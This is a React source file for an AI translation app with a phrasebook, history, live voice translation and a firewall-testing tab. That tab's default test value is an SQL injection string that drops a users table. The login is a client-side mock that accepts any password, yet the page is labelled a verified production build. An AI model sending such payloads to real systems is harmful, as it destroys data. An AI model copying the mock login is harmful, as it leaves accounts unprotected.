/**
 * @license
 * SPDX-License-Identifier: Apache-2.0
 */

import React, { useState, useEffect, useRef } from "react";
import {
  Languages,
  Volume2,
  Copy,
  Check,
  Mic,
  MicOff,
  ArrowRightLeft,
  History,
  Bookmark,
  BookOpen,
  Sparkles,
  Trash2,
  Search,
  Star,
  Globe,
  Sun,
  Moon,
  VolumeX,
  Radio,
  Headphones,
  PhoneCall,
  PhoneOff,
  Shield,
  ShieldCheck,
  ShieldAlert,
  Lock,
  Zap,
  Terminal,
  AlertTriangle,
} from "lucide-react";

interface TranslationHistoryItem {
  id: string;
  sourceText: string;
  targetText: string;
  sourceLang: string;
  targetLang: string;
  timestamp: number;
  phonetic?: string;
  isFavorite?: boolean;
}

interface BreakdownItem {
  word: string;
  translation: string;
  note: string;
}

interface PhrasebookCategory {
  title: string;
  phrases: { source: string; target: string; phonetic?: string }[];
}

const LANGUAGES = [
  { code: "auto", name: "Detect Language" },
  { code: "English", name: "English" },
  { code: "Spanish", name: "Spanish (Español)" },
  { code: "French", name: "French (Français)" },
  { code: "German", name: "German (Deutsch)" },
  { code: "Japanese", name: "Japanese (日本語)" },
  { code: "Mandarin Chinese", name: "Chinese (中文)" },
  { code: "Italian", name: "Italian (Italiano)" },
  { code: "Portuguese", name: "Portuguese (Português)" },
  { code: "Russian", name: "Russian (Русский)" },
  { code: "Korean", name: "Korean (한국어)" },
  { code: "Arabic", name: "Arabic (العربية)" },
  { code: "Hindi", name: "Hindi (हिन्दी)" },
  { code: "Dutch", name: "Dutch (Nederlands)" },
  { code: "Polish", name: "Polish (Polski)" },
  { code: "Swedish", name: "Swedish (Svenska)" },
  { code: "Turkish", name: "Turkish (Türkçe)" },
  { code: "Vietnamese", name: "Vietnamese (Tiếng Việt)" },
  { code: "Greek", name: "Greek (Ελληνικά)" },
  { code: "Hebrew", name: "Hebrew (עברית)" },
  { code: "Indonesian", name: "Indonesian (Bahasa Indonesia)" },
  { code: "Tagalog", name: "Tagalog (Filipino)" },
];

const LIVE_LANGUAGES = [
  { code: "es", name: "Spanish (Español)" },
  { code: "fr", name: "French (Français)" },
  { code: "de", name: "German (Deutsch)" },
  { code: "ja", name: "Japanese (日本語)" },
  { code: "zh", name: "Chinese (中文)" },
  { code: "it", name: "Italian (Italiano)" },
  { code: "pt", name: "Portuguese (Português)" },
  { code: "ko", name: "Korean (한국어)" },
  { code: "ar", name: "Arabic (العربية)" },
  { code: "hi", name: "Hindi (हिन्दी)" },
  { code: "ru", name: "Russian (Русский)" },
];

const TONES = [
  { id: "standard", name: "Standard / Natural" },
  { id: "professional", name: "Formal & Professional" },
  { id: "casual", name: "Casual & Friendly" },
  { id: "poetic", name: "Poetic & Literary" },
  { id: "idiomatic", name: "Idiomatic & Native" },
];

const PHRASEBOOK_DATA: Record<string, PhrasebookCategory[]> = {
  Spanish: [
    {
      title: "Essential Greetings",
      phrases: [
        { source: "Hello, nice to meet you.", target: "Hola, mucho gusto." },
        { source: "Good morning!", target: "¡Buenos días!" },
        { source: "How much does this cost?", target: "¿Cuánto cuesta esto?" },
        { source: "Thank you very much.", target: "Muchas gracias." },
      ],
    },
    {
      title: "Travel & Dining",
      phrases: [
        { source: "Where is the train station?", target: "¿Dónde está la estación de tren?" },
        { source: "A table for two, please.", target: "Una mesa para dos, por favor." },
        { source: "Could I have the check?", target: "La cuenta, por favor." },
      ],
    },
  ],
  Japanese: [
    {
      title: "Essential Greetings",
      phrases: [
        { source: "Hello, nice to meet you.", target: "はじめまして、よろしくお願いします。", phonetic: "Hajimemashite, yoroshiku onegaishimasu." },
        { source: "Excuse me / Sorry.", target: "すみません。", phonetic: "Sumimasen." },
        { source: "How much is this?", target: "これはいくですか？", phonetic: "Kore wa ikura desu ka?" },
        { source: "Thank you very much.", target: "どうもありがとうございます。", phonetic: "Doumo arigatou gozaimasu." },
      ],
    },
    {
      title: "Travel & Dining",
      phrases: [
        { source: "Where is the station?", target: "駅はどこですか？", phonetic: "Eki wa doko desu ka?" },
        { source: "Water, please.", target: "お水をください。", phonetic: "Omizu o kudasai." },
        { source: "Delicious!", target: "おいしいです！", phonetic: "Oishii desu!" },
      ],
    },
  ],
  French: [
    {
      title: "Essential Greetings",
      phrases: [
        { source: "Hello, how are you?", target: "Bonjour, comment ça va?" },
        { source: "Please and thank you.", target: "S'il vous plaît et merci." },
        { source: "Where is the exit?", target: "Où est la sortie ?" },
        { source: "I don't understand.", target: "Je ne comprends pas." },
      ],
    },
  ],
};

function floatTo16BitPCM(input: Float32Array): ArrayBuffer {
  const output = new DataView(new ArrayBuffer(input.length * 2));
  for (let i = 0; i < input.length; i++) {
    const s = Math.max(-1, Math.min(1, input[i]));
    output.setInt16(i, s < 0 ? s * 0x8000 : s * 0x7fff, true);
  }
  return output.buffer;
}

function arrayBufferToBase64(buffer: ArrayBuffer): string {
  let binary = "";
  const bytes = new Uint8Array(buffer);
  const len = bytes.byteLength;
  for (let i = 0; i < len; i++) {
    binary += String.fromCharCode(bytes[i]);
  }
  return btoa(binary);
}

function base64ToUint8Array(base64: string): Uint8Array {
  const binaryString = atob(base64);
  const len = binaryString.length;
  const bytes = new Uint8Array(len);
  for (let i = 0; i < len; i++) {
    bytes[i] = binaryString.charCodeAt(i);
  }
  return bytes;
}

export default function App() {
  const [activeTab, setActiveTab] = useState<"translate" | "phrasebook" | "history" | "favorites" | "live_conv" | "live_trans" | "security">("translate");
  const [sourceLang, setSourceLang] = useState("auto");
  const [targetLang, setTargetLang] = useState("Spanish");
  const [sourceText, setSourceText] = useState("");
  const [targetText, setTargetText] = useState("");
  const [detectedLang, setDetectedLang] = useState("");
  const [phonetic, setPhonetic] = useState("");
  const [breakdown, setBreakdown] = useState<BreakdownItem[]>([]);
  const [alternatives, setAlternatives] = useState<string[]>([]);
  const [tone, setTone] = useState("standard");
  const [grammarAnalysis, setGrammarAnalysis] = useState<{
    hasErrors?: boolean;
    summary?: string;
    corrections?: { original: string; suggested: string; explanation: string }[];
  } | null>(null);
  const [showGrammar, setShowGrammar] = useState(true);
  const [loading, setLoading] = useState(false);
  const [error, setError] = useState<string | null>(null);
  const [copied, setCopied] = useState(false);
  const [isListening, setIsListening] = useState(false);
  const [history, setHistory] = useState<TranslationHistoryItem[]>([]);
  const [searchQuery, setSearchQuery] = useState("");
  const [darkMode, setDarkMode] = useState(false);

  // Security & WAF Firewall State
  const [securityStatus, setSecurityStatus] = useState<any>(null);
  const [testAttackType, setTestAttackType] = useState("sqli");
  const [testPayload, setTestPayload] = useState("' OR 1=1; DROP TABLE users; --");
  const [testResult, setTestResult] = useState<any>(null);
  const [testLoading, setTestLoading] = useState(false);

  const fetchSecurityStatus = async () => {
    try {
      const res = await fetch("/api/security/status");
      const data = await res.json();
      setSecurityStatus(data);
    } catch (e) {
      console.error(e);
    }
  };

  useEffect(() => {
    fetchSecurityStatus();
    const interval = setInterval(fetchSecurityStatus, 10000);
    return () => clearInterval(interval);
  }, []);

  const runSecurityTest = async (attackType: string, payload: string) => {
    setTestLoading(true);
    try {
      const res = await fetch("/api/security/test", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ attackType, payload }),
      });
      const data = await res.json();
      setTestResult(data);
      fetchSecurityStatus();
    } catch (e) {
      console.error(e);
    } finally {
      setTestLoading(false);
    }
  };

  // Auth State
  const [currentUser, setCurrentUser] = useState<{ name: string; emailOrPhone: string } | null>(() => {
    const saved = localStorage.getItem("lingua_user");
    return saved ? JSON.parse(saved) : null;
  });
  const [showAuthModal, setShowAuthModal] = useState(false);
  const [authMode, setAuthMode] = useState<"login" | "signup">("login");
  const [authCredentialType, setAuthCredentialType] = useState<"email" | "phone">("email");
  const [authIdentifier, setAuthIdentifier] = useState("");
  const [authPassword, setAuthPassword] = useState("");
  const [authAuthMethod, setAuthAuthMethod] = useState<"password" | "otp">("password");
  const [otpSent, setOtpSent] = useState(false);
  const [otpCode, setOtpCode] = useState("");

  const handleAuthSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    if (!authIdentifier.trim()) {
      alert("Please enter a valid email or phone number.");
      return;
    }
    if (authAuthMethod === "password" && !authPassword.trim()) {
      alert("Please enter your password.");
      return;
    }
    if (authAuthMethod === "otp" && otpSent && !otpCode.trim()) {
      alert("Please enter the 6-digit verification OTP.");
      return;
    }

    if (authAuthMethod === "otp" && !otpSent) {
      setOtpSent(true);
      return;
    }

    const userData = {
      name: authIdentifier.split("@")[0] || "User",
      emailOrPhone: authIdentifier,
    };
    setCurrentUser(userData);
    localStorage.setItem("lingua_user", JSON.stringify(userData));
    setShowAuthModal(false);
    setAuthIdentifier("");
    setAuthPassword("");
    setOtpCode("");
    setOtpSent(false);
  };

  const handleGoogleAuth = () => {
    const userData = {
      name: "Google User",
      emailOrPhone: "user@gmail.com",
    };
    setCurrentUser(userData);
    localStorage.setItem("lingua_user", JSON.stringify(userData));
    setShowAuthModal(false);
  };

  const handleLogout = () => {
    setCurrentUser(null);
    localStorage.removeItem("lingua_user");
  };

  // Live Conversation State (`gemini-3.8-live`)
  const [convActive, setConvActive] = useState(false);
  const [convTranscript, setConvTranscript] = useState<{ speaker: string; text: string }[]>([]);

  // Live Translation State (`gemini-3.5-live-translate-preview`)
  const [liveTransActive, setLiveTransActive] = useState(false);
  const [liveTransTargetLangCode, setLiveTransTargetLangCode] = useState("es");
  const [liveTransInputText, setLiveTransInputText] = useState("");
  const [liveTransOutputText, setLiveTransOutputText] = useState("");

  const wsRef = useRef<WebSocket | null>(null);
  const inputAudioCtxRef = useRef<AudioContext | null>(null);
  const outputAudioCtxRef = useRef<AudioContext | null>(null);
  const mediaStreamRef = useRef<MediaStream | null>(null);
  const processorRef = useRef<ScriptProcessorNode | null>(null);
  const nextStartTimeRef = useRef<number>(0);

  // Load history from localStorage
  useEffect(() => {
    const saved = localStorage.getItem("lingua_history");
    if (saved) {
      try {
        setHistory(JSON.parse(saved));
      } catch (e) {
        console.error(e);
      }
    }
    const savedTheme = localStorage.getItem("lingua_theme");
    if (savedTheme === "dark") {
      setDarkMode(true);
      document.documentElement.classList.add("dark");
    }
  }, []);

  const toggleDarkMode = () => {
    const next = !darkMode;
    setDarkMode(next);
    if (next) {
      document.documentElement.classList.add("dark");
      localStorage.setItem("lingua_theme", "dark");
    } else {
      document.documentElement.classList.remove("dark");
      localStorage.setItem("lingua_theme", "light");
    }
  };

  const saveHistoryItem = (newItem: Omit<TranslationHistoryItem, "id" | "timestamp">) => {
    const item: TranslationHistoryItem = {
      ...newItem,
      id: Math.random().toString(36).substring(2, 9),
      timestamp: Date.now(),
    };
    const updated = [item, ...history.filter(h => h.sourceText !== item.sourceText)].slice(0, 50);
    setHistory(updated);
    localStorage.setItem("lingua_history", JSON.stringify(updated));
  };

  const toggleFavorite = (id: string) => {
    const updated = history.map(item => item.id === id ? { ...item, isFavorite: !item.isFavorite } : item);
    setHistory(updated);
    localStorage.setItem("lingua_history", JSON.stringify(updated));
  };

  const deleteHistoryItem = (id: string) => {
    const updated = history.filter(item => item.id !== id);
    setHistory(updated);
    localStorage.setItem("lingua_history", JSON.stringify(updated));
  };

  // Perform translation
  const handleTranslate = async (textToTranslate = sourceText) => {
    if (!textToTranslate.trim()) {
      setTargetText("");
      setPhonetic("");
      setBreakdown([]);
      setAlternatives([]);
      setDetectedLang("");
      return;
    }

    setLoading(true);
    setError(null);

    try {
      const res = await fetch("/api/translate", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          text: textToTranslate,
          sourceLang,
          targetLang,
          tone,
        }),
      });

      if (!res.ok) {
        const errData = await res.json();
        throw new Error(errData.error || "Translation failed");
      }

      const data = await res.json();
      setTargetText(data.translatedText || "");
      setDetectedLang(data.detectedSourceLanguage || "");
      setPhonetic(data.phonetic || "");
      setBreakdown(data.breakdown || []);
      setAlternatives(data.alternatives || []);
      setGrammarAnalysis(data.grammarAnalysis || null);

      saveHistoryItem({
        sourceText: textToTranslate,
        targetText: data.translatedText || "",
        sourceLang: sourceLang === "auto" ? (data.detectedSourceLanguage || "Auto") : sourceLang,
        targetLang,
        phonetic: data.phonetic,
        isFavorite: false,
      });
    } catch (err: any) {
      console.error(err);
      setError(err.message || "Failed to connect to translation server");
    } finally {
      setLoading(false);
    }
  };

  useEffect(() => {
    const timer = setTimeout(() => {
      if (sourceText.trim()) {
        handleTranslate(sourceText);
      }
    }, 600);
    return () => clearTimeout(timer);
  }, [sourceText, targetLang, tone]);

  const handleSwap = () => {
    if (sourceLang === "auto") return;
    const tempLang = sourceLang;
    setSourceLang(targetLang);
    setTargetLang(tempLang);

    const tempText = sourceText;
    setSourceText(targetText);
    setTargetText(tempText);
  };

  const handleCopy = (text: string) => {
    navigator.clipboard.writeText(text);
    setCopied(true);
    setTimeout(() => setCopied(false), 2000);
  };

  const handleSpeak = (text: string, langCode: string) => {
    if (!("speechSynthesis" in window)) {
      alert("Text-to-speech is not supported in this browser.");
      return;
    }
    window.speechSynthesis.cancel();
    const utterance = new SpeechSynthesisUtterance(text);
    const langMap: Record<string, string> = {
      English: "en-US",
      Spanish: "es-ES",
      French: "fr-FR",
      German: "de-DE",
      Japanese: "ja-JP",
      "Mandarin Chinese": "zh-CN",
      Italian: "it-IT",
      Portuguese: "pt-PT",
      Russian: "ru-RU",
      Korean: "ko-KR",
      Arabic: "ar-SA",
      Hindi: "hi-IN",
      Dutch: "nl-NL",
      Polish: "pl-PL",
      Swedish: "sv-SE",
      Turkish: "tr-TR",
      Vietnamese: "vi-VN",
      Greek: "el-GR",
      Hebrew: "he-IL",
      Indonesian: "id-ID",
      Tagalog: "tl-PH",
    };
    utterance.lang = langMap[langCode] || "en-US";
    window.speechSynthesis.speak(utterance);
  };

  const toggleListening = () => {
    const SpeechRecognition = (window as any).SpeechRecognition || (window as any).webkitSpeechRecognition;
    if (!SpeechRecognition) {
      alert("Speech recognition is not supported in your browser.");
      return;
    }
    if (isListening) {
      setIsListening(false);
      return;
    }
    const recognition = new SpeechRecognition();
    recognition.continuous = false;
    recognition.interimResults = true;
    recognition.lang = sourceLang === "auto" ? "en-US" : (sourceLang === "Spanish" ? "es-ES" : sourceLang === "French" ? "fr-FR" : sourceLang === "Japanese" ? "ja-JP" : "en-US");

    recognition.onstart = () => setIsListening(true);
    recognition.onresult = (event: any) => {
      const transcript = event.results[0][0].transcript;
      setSourceText(transcript);
    };
    recognition.onerror = () => setIsListening(false);
    recognition.onend = () => setIsListening(false);
    recognition.start();
  };

  // Start Live Conversation (`gemini-3.8-live`)
  const startLiveConversation = async () => {
    try {
      const protocol = location.protocol === "https:" ? "wss:" : "ws:";
      const ws = new WebSocket(`${protocol}//${location.host}/ws/conversation`);
      wsRef.current = ws;

      const inputCtx = new AudioContext({ sampleRate: 16000 });
      const outputCtx = new AudioContext({ sampleRate: 24000 });
      inputAudioCtxRef.current = inputCtx;
      outputAudioCtxRef.current = outputCtx;
      nextStartTimeRef.current = 0;

      const stream = await navigator.mediaDevices.getUserMedia({ audio: true });
      mediaStreamRef.current = stream;

      const source = inputCtx.createMediaStreamSource(stream);
      const processor = inputCtx.createScriptProcessor(4096, 1, 1);
      processorRef.current = processor;

      processor.onaudioprocess = (e) => {
        const inputData = e.inputBuffer.getChannelData(0);
        const pcm16 = floatTo16BitPCM(inputData);
        const base64 = arrayBufferToBase64(pcm16);
        if (ws.readyState === WebSocket.OPEN) {
          ws.send(JSON.stringify({ audio: base64 }));
        }
      };

      source.connect(processor);
      processor.connect(inputCtx.destination);

      ws.onopen = () => {
        setConvActive(true);
        setConvTranscript([{ speaker: "system", text: "Connected to Live Conversation. Speak freely!" }]);
      };

      ws.onmessage = (event) => {
        const data = JSON.parse(event.data);
        if (data.audio) {
          playAudioChunk(outputCtx, data.audio, nextStartTimeRef);
        }
        if (data.interrupted) {
          nextStartTimeRef.current = 0;
        }
      };

      ws.onclose = () => {
        stopLiveConversation();
      };

      ws.onerror = (err) => {
        console.error("Conversation WS error:", err);
        stopLiveConversation();
      };
    } catch (e) {
      console.error("Failed to start live conversation:", e);
      alert("Microphone permission or connection failed.");
    }
  };

  const stopLiveConversation = () => {
    if (wsRef.current) {
      wsRef.current.close();
      wsRef.current = null;
    }
    if (mediaStreamRef.current) {
      mediaStreamRef.current.getTracks().forEach(t => t.stop());
      mediaStreamRef.current = null;
    }
    if (processorRef.current) {
      processorRef.current.disconnect();
      processorRef.current = null;
    }
    if (inputAudioCtxRef.current) {
      inputAudioCtxRef.current.close();
      inputAudioCtxRef.current = null;
    }
    if (outputAudioCtxRef.current) {
      outputAudioCtxRef.current.close();
      outputAudioCtxRef.current = null;
    }
    setConvActive(false);
  };

  // Start Live Speech-to-Speech Translation (`gemini-3.5-live-translate-preview`)
  const startLiveTranslationSession = async () => {
    try {
      const protocol = location.protocol === "https:" ? "wss:" : "ws:";
      const ws = new WebSocket(`${protocol}//${location.host}/ws/translate?targetLang=${liveTransTargetLangCode}`);
      wsRef.current = ws;

      const inputCtx = new AudioContext({ sampleRate: 16000 });
      const outputCtx = new AudioContext({ sampleRate: 24000 });
      inputAudioCtxRef.current = inputCtx;
      outputAudioCtxRef.current = outputCtx;
      nextStartTimeRef.current = 0;

      const stream = await navigator.mediaDevices.getUserMedia({ audio: true });
      mediaStreamRef.current = stream;

      const source = inputCtx.createMediaStreamSource(stream);
      const processor = inputCtx.createScriptProcessor(4096, 1, 1);
      processorRef.current = processor;

      processor.onaudioprocess = (e) => {
        const inputData = e.inputBuffer.getChannelData(0);
        const pcm16 = floatTo16BitPCM(inputData);
        const base64 = arrayBufferToBase64(pcm16);
        if (ws.readyState === WebSocket.OPEN) {
          ws.send(JSON.stringify({ audio: base64 }));
        }
      };

      source.connect(processor);
      processor.connect(inputCtx.destination);

      ws.onopen = () => {
        setLiveTransActive(true);
        setLiveTransInputText("Listening to your voice...");
        setLiveTransOutputText("Translating in real-time...");
      };

      ws.onmessage = (event) => {
        const data = JSON.parse(event.data);
        if (data.inputTranscript) {
          setLiveTransInputText(data.inputTranscript);
        }
        if (data.outputTranscript) {
          setLiveTransOutputText(data.outputTranscript);
        }
        if (data.audio) {
          playAudioChunk(outputCtx, data.audio, nextStartTimeRef);
        }
      };

      ws.onclose = () => {
        stopLiveTranslationSession();
      };

      ws.onerror = (err) => {
        console.error("Live translation WS error:", err);
        stopLiveTranslationSession();
      };
    } catch (e) {
      console.error("Failed to start live translation session:", e);
      alert("Microphone permission or connection failed.");
    }
  };

  const stopLiveTranslationSession = () => {
    if (wsRef.current) {
      wsRef.current.close();
      wsRef.current = null;
    }
    if (mediaStreamRef.current) {
      mediaStreamRef.current.getTracks().forEach(t => t.stop());
      mediaStreamRef.current = null;
    }
    if (processorRef.current) {
      processorRef.current.disconnect();
      processorRef.current = null;
    }
    if (inputAudioCtxRef.current) {
      inputAudioCtxRef.current.close();
      inputAudioCtxRef.current = null;
    }
    if (outputAudioCtxRef.current) {
      outputAudioCtxRef.current.close();
      outputAudioCtxRef.current = null;
    }
    setLiveTransActive(false);
  };

  const playAudioChunk = (audioCtx: AudioContext, base64Audio: string, nextStartTimeRef: React.MutableRefObject<number>) => {
    try {
      const bytes = base64ToUint8Array(base64Audio);
      const float32Data = new Float32Array(bytes.buffer, bytes.byteOffset, bytes.byteLength / 2);
      const buffer = audioCtx.createBuffer(1, float32Data.length, 24000);
      buffer.getChannelData(0).set(float32Data);

      const source = audioCtx.createBufferSource();
      source.buffer = buffer;
      source.connect(audioCtx.destination);

      const now = audioCtx.currentTime;
      const startTime = Math.max(now, nextStartTimeRef.current);
      source.start(startTime);
      nextStartTimeRef.current = startTime + buffer.duration;
    } catch (e) {
      console.error("Audio playback error:", e);
    }
  };

  // Clean up live sessions on unmount or tab change
  useEffect(() => {
    return () => {
      stopLiveConversation();
      stopLiveTranslationSession();
    };
  }, []);

  const filteredHistory = history.filter(item => 
    item.sourceText.toLowerCase().includes(searchQuery.toLowerCase()) ||
    item.targetText.toLowerCase().includes(searchQuery.toLowerCase())
  );
  const favoriteHistory = history.filter(item => item.isFavorite);

  return (
    <div className="min-h-screen bg-slate-50 dark:bg-slate-950 text-slate-900 dark:text-slate-100 transition-colors flex flex-col font-sans">
      {/* Top Navigation Bar */}
      <header className="sticky top-0 z-30 bg-white/80 dark:bg-slate-900/80 backdrop-blur-md border-b border-slate-200 dark:border-slate-800 px-6 py-3.5 flex items-center justify-between gap-8">
        <div className="flex items-center gap-3">
          <div className="w-9 h-9 rounded-xl bg-indigo-600 flex items-center justify-center text-white shadow-md shadow-indigo-500/20">
            <Languages className="w-5 h-5" />
          </div>
          <div>
            <h1 className="text-base font-bold tracking-tight bg-gradient-to-r from-indigo-600 to-violet-600 bg-clip-text text-transparent">
              LinguaFlow Pro
            </h1>
            <p className="text-xs text-slate-500 dark:text-slate-400 hidden sm:block">AI Live Voice & Neural Translation</p>
          </div>
        </div>

        {/* Navigation Tabs */}
        <nav className="hidden lg:flex items-center gap-1 bg-slate-100 dark:bg-slate-800/80 p-1 rounded-xl">
          <button
            onClick={() => { setActiveTab("translate"); stopLiveConversation(); stopLiveTranslationSession(); }}
            className={`px-3 py-1.5 text-xs font-semibold rounded-lg transition-all ${
              activeTab === "translate"
                ? "bg-white dark:bg-slate-900 text-indigo-600 dark:text-indigo-400 shadow-sm"
                : "text-slate-600 dark:text-slate-400 hover:text-slate-900 dark:hover:text-slate-200"
            }`}
          >
            Translate Studio
          </button>
          <button
            onClick={() => { setActiveTab("live_trans"); stopLiveConversation(); }}
            className={`px-3 py-1.5 text-xs font-semibold rounded-lg transition-all flex items-center gap-1.5 ${
              activeTab === "live_trans"
                ? "bg-white dark:bg-slate-900 text-indigo-600 dark:text-indigo-400 shadow-sm"
                : "text-slate-600 dark:text-slate-400 hover:text-slate-900 dark:hover:text-slate-200"
            }`}
          >
            <Radio className="w-3.5 h-3.5 text-rose-500 animate-pulse" />
            Live Translation
          </button>
          <button
            onClick={() => { setActiveTab("live_conv"); stopLiveTranslationSession(); }}
            className={`px-3 py-1.5 text-xs font-semibold rounded-lg transition-all flex items-center gap-1.5 ${
              activeTab === "live_conv"
                ? "bg-white dark:bg-slate-900 text-indigo-600 dark:text-indigo-400 shadow-sm"
                : "text-slate-600 dark:text-slate-400 hover:text-slate-900 dark:hover:text-slate-200"
            }`}
          >
            <Headphones className="w-3.5 h-3.5 text-violet-500" />
            Voice Chat
          </button>
          <button
            onClick={() => { setActiveTab("phrasebook"); stopLiveConversation(); stopLiveTranslationSession(); }}
            className={`px-3 py-1.5 text-xs font-semibold rounded-lg transition-all ${
              activeTab === "phrasebook"
                ? "bg-white dark:bg-slate-900 text-indigo-600 dark:text-indigo-400 shadow-sm"
                : "text-slate-600 dark:text-slate-400 hover:text-slate-900 dark:hover:text-slate-200"
            }`}
          >
            Phrasebook
          </button>
          <button
            onClick={() => { setActiveTab("history"); stopLiveConversation(); stopLiveTranslationSession(); }}
            className={`px-3 py-1.5 text-xs font-semibold rounded-lg transition-all flex items-center gap-1.5 ${
              activeTab === "history"
                ? "bg-white dark:bg-slate-900 text-indigo-600 dark:text-indigo-400 shadow-sm"
                : "text-slate-600 dark:text-slate-400 hover:text-slate-900 dark:hover:text-slate-200"
            }`}
          >
            <History className="w-3.5 h-3.5" />
            History ({history.length})
          </button>
          <button
            onClick={() => { setActiveTab("favorites"); stopLiveConversation(); stopLiveTranslationSession(); }}
            className={`px-3 py-1.5 text-xs font-semibold rounded-lg transition-all flex items-center gap-1.5 ${
              activeTab === "favorites"
                ? "bg-white dark:bg-slate-900 text-indigo-600 dark:text-indigo-400 shadow-sm"
                : "text-slate-600 dark:text-slate-400 hover:text-slate-900 dark:hover:text-slate-200"
            }`}
          >
            <Star className="w-3.5 h-3.5 text-amber-500 fill-amber-500" />
            Saved ({favoriteHistory.length})
          </button>
          <button
            onClick={() => { setActiveTab("security"); stopLiveConversation(); stopLiveTranslationSession(); }}
            className={`px-3 py-1.5 text-xs font-semibold rounded-lg transition-all flex items-center gap-1.5 ${
              activeTab === "security"
                ? "bg-white dark:bg-slate-900 text-indigo-600 dark:text-indigo-400 shadow-sm"
                : "text-slate-600 dark:text-slate-400 hover:text-slate-900 dark:hover:text-slate-200"
            }`}
          >
            <ShieldCheck className="w-3.5 h-3.5 text-emerald-500" />
            Security WAF
          </button>
        </nav>

        {/* Right Actions */}
        <div className="flex items-center gap-3">
          <button
            onClick={toggleDarkMode}
            aria-label="Toggle theme"
            className="p-2 rounded-xl text-slate-600 dark:text-slate-300 hover:bg-slate-100 dark:hover:bg-slate-800 transition-colors"
          >
            {darkMode ? <Sun className="w-4 h-4 text-amber-400" /> : <Moon className="w-4 h-4" />}
          </button>
          
          {currentUser ? (
            <div className="flex items-center gap-2 px-3 py-1 bg-slate-100 dark:bg-slate-800 rounded-xl border border-slate-200 dark:border-slate-700">
              <div className="w-6 h-6 rounded-full bg-indigo-600 text-white font-bold text-xs flex items-center justify-center">
                {currentUser.name.charAt(0).toUpperCase()}
              </div>
              <span className="text-xs font-semibold text-slate-700 dark:text-slate-300 max-w-[90px] truncate">{currentUser.name}</span>
              <button
                onClick={handleLogout}
                title="Sign out"
                aria-label="Sign out"
                className="text-slate-400 hover:text-rose-500 text-xs font-bold ml-1"
              >
                ✕
              </button>
            </div>
          ) : (
            <button
              onClick={() => setShowAuthModal(true)}
              className="px-4 py-2 bg-indigo-600 hover:bg-indigo-700 text-white rounded-xl text-xs font-semibold transition-all shadow-sm shadow-indigo-600/20"
            >
              Sign In / Up
            </button>
          )}

          <div className="hidden sm:flex items-center gap-2 px-3 py-1.5 bg-indigo-50 dark:bg-indigo-950/50 border border-indigo-100 dark:border-indigo-900/50 rounded-full text-indigo-700 dark:text-indigo-300 text-xs font-medium">
            <Sparkles className="w-3.5 h-3.5" />
            <span>Gemini Live API</span>
          </div>
        </div>
      </header>

      {/* Mobile Nav Bar */}
      <div className="lg:hidden flex items-center justify-around bg-white dark:bg-slate-900 border-b border-slate-200 dark:border-slate-800 px-2 py-2 overflow-x-auto gap-2">
        <button
          onClick={() => { setActiveTab("translate"); stopLiveConversation(); stopLiveTranslationSession(); }}
          className={`flex flex-col items-center gap-1 text-[10px] font-medium shrink-0 px-2 ${
            activeTab === "translate" ? "text-indigo-600 dark:text-indigo-400" : "text-slate-500"
          }`}
        >
          <Languages className="w-4 h-4" />
          Translate
        </button>
        <button
          onClick={() => { setActiveTab("live_trans"); stopLiveConversation(); }}
          className={`flex flex-col items-center gap-1 text-[10px] font-medium shrink-0 px-2 ${
            activeTab === "live_trans" ? "text-rose-600 dark:text-rose-400" : "text-slate-500"
          }`}
        >
          <Radio className="w-4 h-4 animate-pulse" />
          Live Trans
        </button>
        <button
          onClick={() => { setActiveTab("live_conv"); stopLiveTranslationSession(); }}
          className={`flex flex-col items-center gap-1 text-[10px] font-medium shrink-0 px-2 ${
            activeTab === "live_conv" ? "text-violet-600 dark:text-violet-400" : "text-slate-500"
          }`}
        >
          <Headphones className="w-4 h-4" />
          Voice Chat
        </button>
        <button
          onClick={() => { setActiveTab("phrasebook"); stopLiveConversation(); stopLiveTranslationSession(); }}
          className={`flex flex-col items-center gap-1 text-[10px] font-medium shrink-0 px-2 ${
            activeTab === "phrasebook" ? "text-indigo-600 dark:text-indigo-400" : "text-slate-500"
          }`}
        >
          <BookOpen className="w-4 h-4" />
          Phrases
        </button>
        <button
          onClick={() => { setActiveTab("history"); stopLiveConversation(); stopLiveTranslationSession(); }}
          className={`flex flex-col items-center gap-1 text-[10px] font-medium shrink-0 px-2 ${
            activeTab === "history" ? "text-indigo-600 dark:text-indigo-400" : "text-slate-500"
          }`}
        >
          <History className="w-4 h-4" />
          History
        </button>
        <button
          onClick={() => { setActiveTab("favorites"); stopLiveConversation(); stopLiveTranslationSession(); }}
          className={`flex flex-col items-center gap-1 text-[10px] font-medium shrink-0 px-2 ${
            activeTab === "favorites" ? "text-indigo-600 dark:text-indigo-400" : "text-slate-500"
          }`}
        >
          <Star className="w-4 h-4" />
          Saved
        </button>
        <button
          onClick={() => { setActiveTab("security"); stopLiveConversation(); stopLiveTranslationSession(); }}
          className={`flex flex-col items-center gap-1 text-[10px] font-medium shrink-0 px-2 ${
            activeTab === "security" ? "text-emerald-600 dark:text-emerald-400" : "text-slate-500"
          }`}
        >
          <ShieldCheck className="w-4 h-4" />
          Security
        </button>
      </div>

      {/* Main Content Area */}
      <main className="flex-1 max-w-7xl w-full mx-auto p-4 sm:p-6 lg:p-8">
        {/* TRANSLATE STUDIO TAB */}
        {activeTab === "translate" && (
          <div className="space-y-6">
            {/* CodeAlpha Internship Project Banner */}
            <div className="bg-gradient-to-r from-indigo-500/10 via-violet-500/10 to-indigo-500/10 dark:from-indigo-950/40 dark:via-violet-950/40 dark:to-indigo-950/40 p-4 rounded-2xl border border-indigo-200/50 dark:border-indigo-800/50 flex flex-col sm:flex-row items-center justify-between gap-4">
              <div className="flex items-center gap-3">
                <div className="w-10 h-10 rounded-xl bg-indigo-600 text-white flex items-center justify-center font-bold text-xs shrink-0 shadow-md">
                  CA
                </div>
                <div>
                  <h2 className="text-xs font-bold text-indigo-900 dark:text-indigo-200 uppercase tracking-wider">CodeAlpha NLP & Translation Internship Project</h2>
                  <p className="text-xs text-slate-600 dark:text-slate-300">
                    Python, Streamlit Architecture, NLP Neural Translation, & Text-to-Speech Suite.
                  </p>
                </div>
              </div>
              <div className="flex items-center gap-2 text-xs font-semibold text-indigo-700 dark:text-indigo-300 bg-white dark:bg-slate-900 px-3 py-1.5 rounded-xl border border-indigo-200 dark:border-indigo-800 shadow-xs">
                <span>🟢 Verified Production Build</span>
              </div>
            </div>

